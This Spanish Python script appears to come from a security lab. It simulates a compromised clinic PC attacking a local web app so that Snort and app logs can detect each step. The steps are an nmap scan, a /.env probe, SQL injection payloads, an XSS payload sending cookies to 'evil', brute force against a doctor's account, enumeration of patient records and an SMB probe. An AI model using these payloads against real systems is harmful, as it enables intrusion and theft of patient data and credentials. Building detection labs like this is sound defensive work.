"""
Simula la actividad de red de un equipo comprometido (PC de recepcion, IP 127.0.0.66)
antes de lanzar el ransomware. Todo ocurre en la maquina local de laboratorio.

Fases (cada una deberia ser detectada por Snort y/o el registro de la app):
  1. Escaneo de puertos del servidor            (nmap)            T1046
  2. Busqueda de archivos sensibles (/.env)                       T1595
  3. SQL Injection y XSS contra el portal                         T1190
  4. Fuerza bruta contra la cuenta de la doctora                  T1110
  5. Enumeracion de expedientes con credencial robada por phishing T1190 / T1078
  6. Intento de conexion SMB (445) para moverse lateralmente      T1021.002
Uso: sudo python3 ataque_red.py [IP_ORIGEN] [URL_APP]
"""
import re
import socket
import subprocess
import sys
import time

import requests
from requests.adapters import HTTPAdapter

ORIGEN = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.66"
URL = sys.argv[2] if len(sys.argv) > 2 else "http://127.0.0.1:5001"


class DesdeOrigen(HTTPAdapter):
    """Hace que las peticiones salgan desde la IP del equipo comprometido."""
    def init_poolmanager(self, *a, **kw):
        kw["source_address"] = (ORIGEN, 0)
        super().init_poolmanager(*a, **kw)


def sesion():
    s = requests.Session()
    s.mount("http://", DesdeOrigen())
    return s


def token(s, ruta):
    m = re.search(r'name="csrf" value="([^"]+)"', s.get(URL + ruta).text)
    return m.group(1) if m else ""


print(f"[atacante {ORIGEN}] 1) Escaneo de puertos con nmap")
r = subprocess.run(["nmap", "-sS", "-Pn", "-n", "-e", "lo", "-S", ORIGEN, "--max-retries", "0",
                    "-p", "1-1024,5000,5001,8080", "127.0.0.1"], capture_output=True, text=True)
for l in r.stdout.splitlines():
    if "/tcp" in l or "Nmap scan report" in l:
        print("     " + l)
time.sleep(1)

print(f"[atacante {ORIGEN}] 2) Buscando /.env")
s = sesion()
print(f"     /.env -> HTTP {s.get(URL + '/.env').status_code}")

print(f"[atacante {ORIGEN}] 3) SQL Injection y XSS")
s.post(URL + "/login", data={"usuario": "admin'-- ", "password": "x", "csrf": token(s, "/login")})
s.get(URL + "/medicos", params={"q": "' UNION SELECT usuario, password_hash FROM usuarios-- "})
s.get(URL + "/medicos", params={"q": "<script>fetch('//evil/'+document.cookie)</script>"})

print(f"[atacante {ORIGEN}] 4) Fuerza bruta contra dra.ruiz")
for pwd in ["123456", "Clinica2026", "Medico123", "ruiz", "Alameda!", "qwerty"]:
    s = sesion()
    r = s.post(URL + "/login", data={"usuario": "dra.ruiz", "password": pwd, "csrf": token(s, "/login")})
    print(f"     dra.ruiz / {pwd:12s} -> HTTP {r.status_code}")

print(f"[atacante {ORIGEN}] 5) Enumeracion de expedientes con credencial robada (luis.garza)")
s = sesion()
s.post(URL + "/login", data={"usuario": "luis.garza", "password": "Paciente2#Lab", "csrf": token(s, "/login")})
for pid in range(1, 6):
    print(f"     /api/pacientes/{pid} -> HTTP {s.get(URL + f'/api/pacientes/{pid}').status_code}")

print(f"[atacante {ORIGEN}] 6) Intento de conexion SMB a 127.0.0.1:445")
c = socket.socket()
c.bind((ORIGEN, 0))
c.settimeout(1)
try:
    c.connect(("127.0.0.1", 445))
    print("     445 abierto")
except OSError as e:
    print(f"     445 -> {e.__class__.__name__} (sin servicio SMB en el laboratorio)")
finally:
    c.close()
